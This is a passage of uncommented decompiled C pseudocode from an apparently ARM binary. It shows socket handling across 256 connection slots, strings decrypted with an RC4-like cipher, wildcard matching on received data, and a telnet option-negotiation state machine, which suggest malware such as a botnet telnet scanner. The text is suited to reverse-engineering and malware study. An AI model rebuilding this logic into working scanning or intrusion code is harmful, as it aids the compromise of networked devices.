              DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
              DAT_000922b8 = (uint)uVar107;
              if (puVar28[0x112] != 0) {
                thunk_FUN_000623e0();
                uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                puVar28[0x112] = 0;
                *(char *)((int)puVar28 + 0x445) = '\0';
                puVar52 = extraout_r1_00;
              }
              DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
              DAT_000922b8 = (uint)uVar107;
              puVar28[3] = 0;
              pcVar93 = (char *)((int)puVar96 + iVar24);
              pcVar93[0] = -1;
              pcVar93[1] = -1;
              pcVar93[2] = -1;
              pcVar93[3] = -1;
              uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
              puVar96 = puVar76;
            }
          }
          DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
          DAT_000922b8 = (uint)uVar107;
          iVar24 = iVar24 + 0x450;
        } while (iVar24 != 0x45000);
      } while (DAT_00092268 == 0);
      uVar97 = 0;
      bVar104 = local_198c != (uint *)0x0;
      if (bVar104) {
        local_198c = (uint *)0xd40;
      }
      if (bVar104) {
        local_198c = (uint *)((uint)local_198c | 0x30000);
      }
      local_1974 = 0;
      local_196c = 0;
      local_1978 = 1;
      local_1970 = local_198c;
      FUN_00065204(uVar102 + 1,local_18e8,local_1968,&local_1978);
      local_1990 = 0x1c;
LAB_0004f18c:
      puVar52 = DAT_00092264;
      puVar96 = DAT_00092264 + uVar97 * 0x114;
      puVar28 = DAT_00092264;
      if ((*puVar96 != 0xffffffff) && (puVar76 = DAT_00092264 + uVar97 * 0x114 + 3, *puVar76 == 0xb)
         ) {
        puVar42 = DAT_00092264 + uVar97 * 0x114 + 0x10a;
        uVar102 = *puVar42;
        if (uVar102 == 0) {
          puVar79 = DAT_00092264 + uVar97 * 0x114 + 0x109;
          *puVar79 = 0;
          puVar53 = DAT_0009224c;
          puVar43 = puVar52 + uVar97 * 0x114 + 0x10b;
          *puVar43 = 0;
          uVar102 = uVar97;
          if (*(char *)((int)puVar53 + 0x186) != '\0') {
            FUN_0003b4d0(&local_1278);
            pbVar55 = (byte *)puVar53[0x60];
            uVar98 = (uint)(ushort)puVar53[0x61];
            FUN_00037950(&local_278,&local_1278,0x100);
            if (uVar98 != 0) {
              iVar24 = 0;
              uVar78 = 0;
              iVar26 = 0;
              uVar75 = 1;
              do {
                iVar24 = (iVar24 + 1) % 0x100;
                bVar50 = *(byte *)((int)&local_278 + iVar24);
                uVar78 = bVar50 + uVar78;
                sVar1 = (short)iVar24 + ((ushort)uVar78 & 0xff);
                iVar32 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00
                                              ));
                bVar2 = *(byte *)((int)&local_278 + iVar32);
                *(undefined1 *)((int)&local_278 + iVar24) =
                     *(undefined1 *)((int)&local_278 + (uVar78 & 0xff));
                iVar26 = (uint)bVar2 + iVar26;
                *(byte *)((int)&local_278 + (uVar78 & 0xff)) = bVar50;
                uVar84 = (uVar75 >> 0x1f | uVar75 << 1) ^ 0xd800a4;
                uVar102 = (uint)*pbVar55;
                if (-1 < (int)uVar75) {
                  uVar84 = uVar75 >> 0x1f | uVar75 << 1;
                }
                uVar98 = uVar98 - 1;
                uVar101 = *(byte *)((int)&local_278 +
                                   ((uint)*(byte *)((int)&local_278 + (iVar26 + uVar78 & 0xff)) +
                                    (uint)*(byte *)((int)&local_278 + iVar32) & 0xff)) ^ uVar84;
                uVar75 = uVar101 & 0xff;
                *pbVar55 = *pbVar55 ^ (byte)(uVar75 >> 4) ^
                           ((byte)(uVar101 << 3) | (byte)(uVar75 >> 5));
                pbVar55 = pbVar55 + 1;
                uVar75 = uVar84;
              } while (uVar98 != 0);
            }
            *(char *)((int)puVar53 + 0x186) = '\0';
          }
          pbVar55 = (byte *)puVar53[0x60];
          uVar75 = puVar52[uVar97 * 0x114 + 6];
          uVar98 = FUN_0006a0a8(pbVar55);
          if (uVar98 <= uVar75) {
            uVar78 = 0;
            pcVar93 = (char *)((int)puVar52 + local_1990);
            do {
              uVar84 = 0;
              if (uVar98 != 0) {
                while( true ) {
                  uVar101 = (uint)pbVar55[uVar84];
                  if (uVar101 != 0x3f) {
                    uVar102 = (uint)(byte)pcVar93[uVar84];
                  }
                  if (uVar101 != 0x3f && uVar102 != uVar101) break;
                  uVar84 = uVar84 + 1;
                  if (uVar98 == uVar84) goto LAB_0004f698;
                }
              }
              if (uVar84 == uVar98) {
LAB_0004f698:
                iVar24 = uVar78 + uVar98;
                goto LAB_0004f69c;
              }
              uVar78 = uVar78 + 1;
              pcVar93 = pcVar93 + 1;
            } while (uVar78 <= uVar75 - uVar98);
          }
          iVar24 = -1;
LAB_0004f69c:
          FUN_0003b4d0(&local_1278);
          uVar102 = (uint)(ushort)puVar53[0x61];
          FUN_00037950(&local_278,&local_1278,0x100);
          puVar28 = (uint *)&local_1278;
          if (uVar102 != 0) {
            iVar26 = 0;
            uVar75 = 0;
            iVar32 = 0;
            uVar98 = 1;
            do {
              iVar26 = (iVar26 + 1) % 0x100;
              bVar50 = *(byte *)((int)&local_278 + iVar26);
              uVar75 = bVar50 + uVar75;
              sVar1 = (short)iVar26 + ((ushort)uVar75 & 0xff);
              iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00))
              ;
              bVar2 = *(byte *)((int)&local_278 + iVar33);
              *(undefined1 *)((int)&local_278 + iVar26) =
                   *(undefined1 *)((int)&local_278 + (uVar75 & 0xff));
              iVar32 = (uint)bVar2 + iVar32;
              *(byte *)((int)&local_278 + (uVar75 & 0xff)) = bVar50;
              uVar78 = (uVar98 >> 0x1f | uVar98 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar98) {
                uVar78 = uVar98 >> 0x1f | uVar98 << 1;
              }
              uVar102 = uVar102 - 1;
              uVar84 = *(byte *)((int)&local_278 +
                                ((uint)*(byte *)((int)&local_278 + (iVar32 + uVar75 & 0xff)) +
                                 (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar78;
              uVar98 = uVar84 & 0xff;
              *pbVar55 = *pbVar55 ^ (byte)(uVar98 >> 4) ^
                         ((byte)(uVar84 << 3) | (byte)(uVar98 >> 5));
              puVar28 = (uint *)0xd800a4;
              pbVar55 = pbVar55 + 1;
              uVar98 = uVar78;
            } while (uVar102 != 0);
          }
          *(char *)((int)puVar53 + 0x186) = '\x01';
          if (0 < iVar24) {
            puVar52[uVar97 * 0x114 + 6] = 0;
            iVar24 = FUN_00056380(puVar96);
            if (iVar24 != 0) {
              uVar102 = *puVar42;
              puVar52[uVar97 * 0x114 + 2] = 300;
              goto LAB_0004f1e0;
            }
            if (-1 < (int)*puVar96) {
              FUN_0006b6d4();
            }
            uVar102 = puVar52[uVar97 * 0x114 + 0x110];
            if (uVar102 < 3) {
              iVar24 = (&DAT_00091e08)[uVar102 * 9];
              if (0 < iVar24) {
                (&DAT_00091e08)[uVar102 * 9] = iVar24 + -1;
              }
            }
            puVar52[uVar97 * 0x114 + 0x10e] = 0;
            puVar52[uVar97 * 0x114 + 0x110] = 0xffffffff;
            uVar102 = *puVar79;
            puVar52[uVar97 * 0x114 + 0x10f] = 0;
            if (uVar102 != 0) {
              thunk_FUN_000623e0();
              *puVar79 = 0;
              *puVar42 = 0;
LAB_0004f868:
              *puVar43 = 0;
            }
LAB_0004f86c:
            if (puVar52[uVar97 * 0x114 + 0x112] != 0) {
              thunk_FUN_000623e0();
              puVar52[uVar97 * 0x114 + 0x112] = 0;
              *(char *)((int)puVar52 + uVar97 * 0x450 + 0x445) = '\0';
            }
LAB_0004f158:
            puVar28 = puVar52 + uVar97 * 0x114 + 0x112;
            *puVar96 = 0xffffffff;
            *puVar76 = 0;
          }
        }
        else {
LAB_0004f1e0:
          puVar28 = puVar52 + uVar97 * 0x114 + 0x10d;
          iVar24 = 1;
          do {
            iVar26 = FUN_00056c68(puVar96);
            if (iVar26 != 0) {
              puVar28 = (uint *)0x0;
              goto LAB_0004f498;
            }
            uVar98 = 0;
            iVar26 = 0x40;
            do {
              iVar32 = FUN_000649b4(*puVar96,&local_1278,0x1000,0x4040);
              if (iVar32 < 1) {
                if ((iVar32 != -1 && iVar32 + 1 < 0 == SCARRY4(iVar32,1)) ||
                   (piVar44 = (int *)FUN_00061db4(), *piVar44 != 0xb)) {
                  uVar102 = *puVar96;
                  if (uVar102 != 0xffffffff && (int)(uVar102 + 1) < 0 == SCARRY4(uVar102,1)) {
                    FUN_0006b6d4();
                  }
                  goto LAB_0004f5d0;
                }
                break;
              }
              uVar98 = iVar32 + uVar98;
              iVar26 = iVar26 + -1;
            } while (iVar26 != 0);
            uVar75 = *puVar42;
            puVar53 = puVar28;
            if (uVar98 == 0) {
LAB_0004f2e8:
              *puVar53 = 0;
            }
            else {
              uVar78 = puVar52[uVar97 * 0x114 + 0x10c];
              iVar26 = (uVar75 - uVar102) * uVar78;
              if ((iVar26 < 1) || ((iVar26 * 2 & 0x7ffffffeU) <= uVar98)) goto LAB_0004f2e8;
              uVar102 = *puVar28;
              *puVar28 = uVar102 + 1;
              if (0 < (int)uVar102) {
                *puVar28 = 0;
                if (8 < (int)uVar78) {
                  uVar102 = uVar78 >> 1;
                  if (uVar78 < 0x10) {
                    uVar102 = 8;
                  }
                  uVar75 = 0;
                  puVar52[uVar97 * 0x114 + 0x10c] = uVar102;
                  puVar53 = puVar42;
                  goto LAB_0004f2e8;
                }
                if (-1 < (int)*puVar96) {
                  FUN_0006b6d4();
                }
LAB_0004f5d0:
                uVar102 = puVar52[uVar97 * 0x114 + 0x110];
                if (uVar102 < 3) {
                  iVar24 = (&DAT_00091e08)[uVar102 * 9];
                  if (0 < iVar24) {
                    (&DAT_00091e08)[uVar102 * 9] = iVar24 + -1;
                  }
                }
                puVar52[uVar97 * 0x114 + 0x110] = 0xffffffff;
                puVar52[uVar97 * 0x114 + 0x10e] = 0;
                puVar52[uVar97 * 0x114 + 0x10f] = 0;
                if (puVar52[uVar97 * 0x114 + 0x109] == 0) goto LAB_0004f86c;
                thunk_FUN_000623e0();
                puVar52[uVar97 * 0x114 + 0x109] = 0;
                puVar52[uVar97 * 0x114 + 0x10b] = 0;
                puVar43 = puVar42;
                goto LAB_0004f868;
              }
            }
            iVar24 = iVar24 + 1;
            uVar102 = uVar75;
          } while (iVar24 != 0x11);
        }
      }
      goto LAB_0004f16c;
    }
    FUN_0006b6d4(DAT_0008bbcc);
  }
  FUN_00061de8(0);
  FUN_000664c8();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
LAB_0004f498:
  do {
    iVar24 = FUN_00064a14(*puVar96,(char *)((int)puVar28 + 0x154c5),0x50 - (int)puVar28);
    if (iVar24 < 1) {
      if ((iVar24 == -1 || iVar24 + 1 < 0 != SCARRY4(iVar24,1)) &&
         (piVar44 = (int *)FUN_00061db4(), *piVar44 == 0xb)) {
        local_1278 = CONCAT44(uVar30,uVar51);
        local_1268 = uVar51;
        uStack_1264 = uVar30;
        local_1258 = uVar51;
        uStack_1254 = uVar30;
        local_1248 = uVar51;
        uStack_1244 = uVar30;
        local_1238 = uVar51;
        uStack_1234 = uVar30;
        local_1228 = uVar51;
        uStack_1224 = uVar30;
        local_1218 = uVar51;
        uStack_1214 = uVar30;
        local_1208 = uVar51;
        uStack_1204 = uVar30;
        uStack_11f8 = uVar82;
        uStack_11f4 = uVar105;
        uVar102 = *puVar96;
        *(uint *)(local_1270 + (uVar102 >> 5) * 4 + -8) =
             *(uint *)(local_1270 + (uVar102 >> 5) * 4 + -8) | 1 << (uVar102 & 0x1f);
        local_278 = uVar12;
        local_270 = uVar13;
        iVar24 = FUN_00065204(uVar102 + 1,0);
        if (0 < iVar24) goto LAB_0004f490;
      }
      if (-1 < (int)*puVar96) {
        FUN_0006b6d4();
      }
      uVar102 = puVar52[uVar97 * 0x114 + 0x110];
      if (uVar102 < 3) {
        iVar24 = (&DAT_00091e08)[uVar102 * 9];
        if (0 < iVar24) {
          (&DAT_00091e08)[uVar102 * 9] = iVar24 + -1;
        }
      }
      puVar52[uVar97 * 0x114 + 0x110] = 0xffffffff;
      puVar52[uVar97 * 0x114 + 0x10e] = 0;
      puVar52[uVar97 * 0x114 + 0x10f] = 0;
      if (puVar52[uVar97 * 0x114 + 0x109] != 0) {
        thunk_FUN_000623e0();
        puVar52[uVar97 * 0x114 + 0x109] = 0;
        puVar52[uVar97 * 0x114 + 0x10b] = 0;
        *puVar42 = 0;
      }
      if (puVar52[uVar97 * 0x114 + 0x112] != 0) {
        thunk_FUN_000623e0();
        puVar52[uVar97 * 0x114 + 0x112] = 0;
        *(char *)((int)puVar52 + uVar97 * 0x450 + 0x445) = '\0';
      }
      goto LAB_0004f158;
    }
    puVar28 = (uint *)(iVar24 + (int)puVar28);
LAB_0004f490:
  } while (puVar28 < (uint *)0x50);
  *puVar76 = 0xc;
  puVar52[uVar97 * 0x114 + 2] = 0x78;
LAB_0004f16c:
  uVar97 = uVar97 + 1;
  local_1990 = local_1990 + 0x450;
  if (uVar97 == 0x100) goto LAB_0004f8b8;
  goto LAB_0004f18c;
LAB_0004f8b8:
  local_19dc = 0x1c;
  iVar26 = 0;
  iVar24 = 0;
  local_19e0 = 0x1b;
  do {
    puVar52 = DAT_00092264 + iVar24 * 0x114;
    uVar102 = *puVar52;
    if (uVar102 != 0xffffffff) {
      puVar96 = DAT_00092264 + iVar24 * 0x114;
      puVar76 = puVar96 + 3;
      puVar28 = puVar76;
      if (*puVar76 != 0) {
        if ((local_1968[uVar102 >> 5] & 1 << (uVar102 & 0x1f)) == 0) {
          if ((local_18e8[uVar102 >> 5] & 1 << (uVar102 & 0x1f)) != 0 && *puVar76 != 1) {
            pcVar54 = (char *)((int)puVar96 + 0x446);
            puVar90 = puVar96 + 6;
            puVar42 = puVar96 + 0x107;
            puVar53 = puVar96 + 0x10d;
            pbVar55 = (byte *)((int)puVar96 + 0x445);
            puVar43 = puVar96 + 0x111;
            puVar79 = puVar96 + 0x10b;
            puVar56 = puVar96 + 0x10a;
            puVar57 = puVar96 + 0x109;
            puVar58 = puVar96 + 0x10f;
            puVar59 = puVar96 + 0x10e;
            pcVar60 = (char *)((int)puVar96 + 0x447);
            puVar61 = puVar96 + 0x112;
            puVar62 = puVar96 + 4;
            puVar63 = puVar96 + 0x108;
            puVar64 = puVar96 + 2;
            puVar65 = puVar96 + 0x110;
            puVar66 = puVar96 + 5;
            puVar67 = puVar96 + 1;
            puVar68 = puVar96 + 7;
            pcVar69 = (char *)((int)DAT_00092264 + local_19e0);
            pcVar70 = (char *)((int)DAT_00092264 + local_19dc);
            pcVar93 = (char *)((int)DAT_00092264 + iVar26);
            piVar44 = (int *)FUN_00061db4();
LAB_0004fbdc:
            if (*puVar90 == 0x400) {
              FUN_000695b4(puVar68,puVar96 + 0x47,0x300);
              *puVar90 = 0x300;
            }
            *piVar44 = 0;
            uVar97 = *puVar90;
            puVar28 = (uint *)*puVar76;
            uVar102 = FUN_000649b4(*puVar52,(char *)((int)puVar68 + uVar97),0x400 - uVar97,0x4000);
            if ((puVar28 == (uint *)0x8) || ((int)uVar102 < 1)) {
              if (uVar102 != 0) goto LAB_0004fd84;
              *piVar44 = 0x68;
              uVar102 = *puVar52;
joined_r0x00056170:
              if (-1 < (int)uVar102) {
                FUN_0006b6d4();
              }
              uVar102 = *puVar65;
joined_r0x000561a0:
              if (uVar102 < 3) {
                iVar32 = (&DAT_00091e08)[uVar102 * 9];
                if (0 < iVar32) {
                  (&DAT_00091e08)[uVar102 * 9] = iVar32 + -1;
                }
              }
              *puVar59 = 0;
              *puVar65 = 0xffffffff;
              *puVar58 = 0;
              if (*puVar57 != 0) {
                thunk_FUN_000623e0();
                *puVar57 = 0;
                *puVar56 = 0;
                *puVar79 = 0;
              }
              if (*puVar61 != 0) {
                thunk_FUN_000623e0();
                *puVar61 = 0;
                *pbVar55 = 0;
              }
              *puVar76 = 0;
              *puVar52 = 0xffffffff;
            }
            else {
              uVar98 = 0;
              if (0xf < uVar102) {
                uVar75 = 0;
                uVar98 = uVar102 & 0xfffffff0;
                do {
                  iVar32 = uVar75 + uVar97;
                  uVar75 = uVar75 + 0x10;
                  auVar106 = VectorCompareEqual(*(undefined1 (*) [16])(pcVar93 + iVar32 + 0x1c),0,1)
                  ;
                  puVar28 = (uint *)(uint)auVar106[0];
                  if ((auVar106 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                    (*(undefined1 (*) [16])(pcVar93 + iVar32 + 0x1c))[0] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x1d] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x1e] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x1f] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x20] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x21] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x22] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100000000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x23] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x1) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x24] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x25] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x10000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x26] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x1000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x27] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x28] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x10000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x29] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x1000000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x2a] = 'A';
                  }
                  if ((auVar106 & (undefined1  [16])0x100000000000000) != (undefined1  [16])0x0) {
                    pcVar93[iVar32 + 0x2b] = 'A';
                  }
                } while (uVar98 != uVar75);
                if (uVar102 == uVar98) goto LAB_0004fd84;
              }
              iVar32 = uVar102 - uVar98;
              pcVar71 = pcVar70 + uVar98 + uVar97;
              do {
                if (*pcVar71 == '\0') {
                  *pcVar71 = 'A';
                }
                pcVar71 = pcVar71 + 1;
                iVar32 = iVar32 + -1;
              } while (iVar32 != 0);
LAB_0004fd84:
              uVar97 = DAT_000922b8;
              if (uVar102 != 0xffffffff && (int)(uVar102 + 1) < 0 == SCARRY4(uVar102,1)) {
                puVar28 = (uint *)(*puVar90 + uVar102);
                *puVar90 = (uint)puVar28;
                *puVar67 = uVar97;
LAB_0004fdb4:
                puVar94 = DAT_0009224c;
                uVar102 = *puVar76;
                switch(uVar102) {
                case 2:
                  puVar91 = puVar90;
                  if (*(char *)((int)DAT_0009224c + 0x18e) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x62];
                    uVar102 = (uint)(ushort)puVar94[99];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      uVar98 = 0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        uVar98 = bVar50 + uVar98;
                        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar78 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (iVar33 + uVar98 & 0xff)) +
                                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar75;
                        uVar97 = uVar78 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4);
                        *pbVar100 = (byte)puVar91 ^ ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar75;
                      } while (uVar102 != 0);
                    }
                    puVar28 = (uint *)*puVar90;
                    *(char *)((int)puVar94 + 0x18e) = '\0';
                  }
                  pbVar100 = (byte *)puVar94[0x62];
                  local_19b0 = (uint *)FUN_0006a0a8(pbVar100);
                  if (puVar28 < local_19b0) {
                    local_19b0 = (uint *)0xffffffff;
                  }
                  else {
                    uVar102 = 0;
                    pcVar71 = pcVar70;
                    do {
                      puVar46 = (uint *)0x0;
                      if (local_19b0 != (uint *)0x0) {
                        while( true ) {
                          puVar86 = (uint *)(uint)pbVar100[(int)puVar46];
                          if (puVar86 != (uint *)0x3f) {
                            puVar91 = (uint *)(uint)(byte)pcVar71[(int)puVar46];
                          }
                          if (puVar86 != (uint *)0x3f && puVar91 != puVar86) break;
                          puVar46 = (uint *)((int)puVar46 + 1);
                          if (local_19b0 == puVar46) goto LAB_00052080;
                        }
                      }
                      if (puVar46 == local_19b0) {
LAB_00052080:
                        local_19b0 = (uint *)(uVar102 + (int)local_19b0);
                        goto LAB_00052088;
                      }
                      uVar102 = uVar102 + 1;
                      pcVar71 = pcVar71 + 1;
                    } while (uVar102 <= (uint)((int)puVar28 - (int)local_19b0));
                    local_19b0 = (uint *)0xffffffff;
                  }
LAB_00052088:
                  FUN_0003b4d0(&local_1278);
                  uVar102 = (uint)(ushort)puVar94[99];
                  FUN_00037950(&local_278,&local_1278,0x100);
                  if (uVar102 != 0) {
                    iVar32 = 0;
                    bVar50 = 0;
                    cVar74 = '\0';
                    uVar97 = 1;
                    do {
                      iVar32 = (iVar32 + 1) % 0x100;
                      cVar3 = *(char *)((int)&local_278 + iVar32);
                      bVar50 = cVar3 + bVar50;
                      sVar1 = (short)iVar32 + (ushort)bVar50;
                      iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                    0xff00));
                      cVar4 = *(char *)((int)&local_278 + iVar33);
                      *(undefined1 *)((int)&local_278 + iVar32) =
                           *(undefined1 *)((int)&local_278 + (uint)bVar50);
                      cVar74 = cVar4 + cVar74;
                      *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                      uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar97) {
                        uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                      }
                      uVar102 = uVar102 - 1;
                      uVar75 = *(byte *)((int)&local_278 +
                                        ((uint)*(byte *)((int)&local_278 +
                                                        (uint)(byte)(cVar74 + bVar50)) +
                                         (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98
                      ;
                      uVar97 = uVar75 & 0xff;
                      *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                  ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                      pbVar100 = pbVar100 + 1;
                      uVar97 = uVar98;
                    } while (uVar102 != 0);
                  }
                  *(char *)((int)puVar94 + 0x18e) = '\x01';
                  if (local_19b0 == (uint *)0xffffffff) {
                    puVar28 = (uint *)*puVar90;
                    if ((int)puVar28 < 1) goto LAB_00055804;
                    local_19bc = (uint *)0x0;
                    puVar94 = puVar68;
                    do {
                      while( true ) {
                        if ((char)*puVar94 != -1) goto LAB_000532a8;
                        pcVar80 = (char *)((int)puVar68 + (int)puVar28);
                        pcVar71 = (char *)((int)puVar94 + 1);
                        if (pcVar80 <= pcVar71) goto LAB_000532a8;
                        cVar74 = *pcVar71;
                        if (cVar74 != -3) break;
                        if (((char *)((int)puVar94 + 2) < pcVar80) &&
                           (*(char *)((int)puVar94 + 2) == '\x1f')) {
                          local_1278 = uVar14;
                          local_278 = CONCAT53(local_278._3_5_,0x1f0000);
                          local_278 = CONCAT62(local_278._2_6_,0xfbff);
                          local_1270[0] = -0x10;
                          FUN_00064a14(*puVar52,&local_278,3);
                          uVar102 = *puVar52;
                          uVar72 = 9;
                          puVar28 = (uint *)&local_1278;
                        }
                        else {
LAB_00053234:
                          pcVar87 = (char *)((int)puVar94 + 2);
                          if (pcVar80 <= pcVar87) goto LAB_000532a8;
                          if (cVar74 == -5) {
                            cVar74 = -3;
LAB_0005325c:
                            *pcVar71 = cVar74;
                          }
                          else if (cVar74 == -3) {
                            cVar74 = -4;
                            goto LAB_0005325c;
                          }
                          if (*pcVar87 == -5) {
                            cVar74 = -3;
LAB_00053280:
                            *pcVar87 = cVar74;
                          }
                          else if (*pcVar87 == -3) {
                            cVar74 = -4;
                            goto LAB_00053280;
                          }
                          uVar102 = *puVar52;
                          uVar72 = 3;
                          puVar28 = puVar94;
                        }
                        FUN_00064a14(uVar102,puVar28,uVar72);
                        local_19bc = (uint *)((int)local_19bc + 3);
                        puVar94 = (uint *)((int)puVar94 + 3);
                        puVar28 = (uint *)*puVar90;
                        if ((int)puVar28 <= (int)local_19bc) goto LAB_000532a8;
                      }
                      if (cVar74 != -1) goto LAB_00053234;
                      local_19bc = (uint *)((int)local_19bc + 2);
                      puVar94 = (uint *)((int)puVar94 + 2);
                      puVar28 = (uint *)*puVar90;
                    } while ((int)local_19bc < (int)puVar28);
LAB_000532a8:
                    if (0 < (int)local_19bc) {
                      uVar102 = 3;
LAB_0005151c:
                      *puVar76 = uVar102;
                      break;
                    }
                  }
                  else {
                    FUN_00064a14(*puVar52,&DAT_00015451,0x12);
                    puVar28 = (uint *)*puVar90;
                    *puVar76 = 0xd;
                  }
                  if (((int)puVar28 < 1) || ((char)*puVar68 == -1)) goto LAB_00055804;
                  *puVar76 = 3;
                  goto LAB_0004fdb4;
                case 3:
                  puVar91 = puVar76;
                  if (*(char *)((int)DAT_0009224c + 0x166) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x58];
                    uVar102 = (uint)(ushort)puVar94[0x59];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        if (-1 < (int)uVar97) {
                          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar75 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar98;
                        uVar97 = uVar75 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar75 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar91;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar98;
                      } while (uVar102 != 0);
                    }
                    *(char *)((int)puVar94 + 0x166) = '\0';
                  }
                  uVar107 = FUN_00058624(puVar94[0x58],&DAT_0001527e);
                  puVar94 = DAT_0009224c;
                  local_19bc = (uint *)((ulonglong)uVar107 >> 0x20);
                  piVar45 = (int *)uVar107;
                  puVar28 = DAT_0009224c;
                  if (*(char *)((int)DAT_0009224c + 0x166) == '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[0x58];
                    uVar102 = (uint)(ushort)puVar94[0x59];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    local_19bc = extraout_r1_02;
                    puVar28 = puVar94;
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      local_19bc = (uint *)0x0;
                      pcVar71 = (char *)0x0;
                      uVar97 = 1;
                      do {
                        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        local_19bc = (uint *)((uint)bVar50 + (int)local_19bc);
